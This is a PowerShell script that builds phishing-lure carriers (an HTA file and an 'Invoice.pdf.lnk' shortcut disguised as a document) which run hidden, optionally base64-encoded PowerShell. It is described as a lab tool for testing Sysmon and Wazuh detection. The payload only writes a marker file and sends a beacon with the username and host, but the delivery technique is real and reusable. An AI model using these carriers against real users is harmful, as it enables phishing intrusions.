<#
=======================================================================
  build-lure.ps1  -  BENIGN phishing-lure generator for an ISOLATED LAB
=======================================================================

  PURPOSE
    Generates a harmless phishing "payload" used to test endpoint telemetry
    and detection in the author's own isolated lab (corp.lab, 10.10.10.0/24,
    no internet route). It reproduces the execution pattern of a commodity
    phishing lure so that Sysmon and Wazuh can be shown catching it.

  THIS IS NOT MALWARE
    The generated carrier runs PowerShell that does exactly two benign things:
      1. appends one line to C:\Users\Public\phish-sim-marker.txt, and
      2. makes a single labelled HTTP GET to the lab listener.
    It downloads nothing, runs no further code, touches no credentials, and
    changes no system setting. It is only meaningful inside this lab, pointed
    at a listener you control on the lab network. Do not use it anywhere else.

  USAGE  (run on WS01, or build on the host and copy the carrier in)
    .\build-lure.ps1 -ListenerIp 10.10.10.50 -ListenerPort 8080
    optional: -OutDir .\out  -Encode   (base64-encode the command, as real
                                         lures often do, to exercise that
                                         detection path)
=======================================================================
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)] [string] $ListenerIp,
    [int]    $ListenerPort = 8080,
    [string] $OutDir = (Join-Path (Get-Location) 'out'),
    [switch] $Encode
)

New-Item -ItemType Directory -Force -Path $OutDir | Out-Null

# --- the benign action the lure performs ------------------------------------
$marker = 'C:\Users\Public\phish-sim-marker.txt'
$beacon = "http://${ListenerIp}:${ListenerPort}/sim-beacon?u=`$env:USERNAME&h=`$env:COMPUTERNAME"
$inner  = @"
`$line = '[lab phishing simulation] ' + (Get-Date -Format o) + ' ' + `$env:USERNAME + '@' + `$env:COMPUTERNAME
Add-Content -Path '$marker' -Value `$line
try { Invoke-WebRequest -UseBasicParsing -TimeoutSec 5 -Uri "$beacon" | Out-Null } catch { }
"@

if ($Encode) {
    $bytes   = [Text.Encoding]::Unicode.GetBytes($inner)
    $enc     = [Convert]::ToBase64String($bytes)
    $psArgs  = "-NoProfile -WindowStyle Hidden -EncodedCommand $enc"
} else {
    $oneLine = ($inner -replace "`r?`n", '; ').Trim('; ')
    $psArgs  = "-NoProfile -WindowStyle Hidden -Command `"$oneLine`""
}
$psExe = 'powershell.exe'

# --- carrier 1: HTA (opened by mshta.exe, no Office needed) ------------------
$htaPath = Join-Path $OutDir 'Invoice-Review.hta'
$htaBody = @"
<html>
<head><title>Invoice Review</title>
<HTA:APPLICATION ID="inv" APPLICATIONNAME="InvoiceReview" SHOWINTASKBAR="no" SINGLEINSTANCE="yes" WINDOWSTATE="minimize"/>
</head>
<script language="VBScript">
  Set sh = CreateObject("WScript.Shell")
  sh.Run "$psExe $($psArgs -replace '"','""')", 0, False
  window.close
</script>
<body><p>Loading secure document...</p></body>
</html>
"@
Set-Content -Path $htaPath -Value $htaBody -Encoding ASCII

# --- carrier 2: shortcut with a deceptive double extension -------------------
$lnkPath = Join-Path $OutDir 'Invoice.pdf.lnk'
$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut($lnkPath)
$lnk.TargetPath       = Join-Path $env:WINDIR 'System32\WindowsPowerShell\v1.0\powershell.exe'
$lnk.Arguments        = $psArgs
$lnk.IconLocation     = 'C:\Windows\System32\shell32.dll,13'   # a document icon
$lnk.WindowStyle      = 7                                       # minimised
$lnk.Description      = 'Invoice'
$lnk.Save()

Write-Host "Built benign lab lures in $OutDir :"
Write-Host "  - Invoice-Review.hta   (opens via mshta.exe)"
Write-Host "  - Invoice.pdf.lnk      (opens via explorer.exe -> powershell.exe)"
Write-Host "Listener expected at http://${ListenerIp}:${ListenerPort}/sim-beacon"
Write-Host "Reminder: isolated lab only. Snapshot the VMs before detonating."
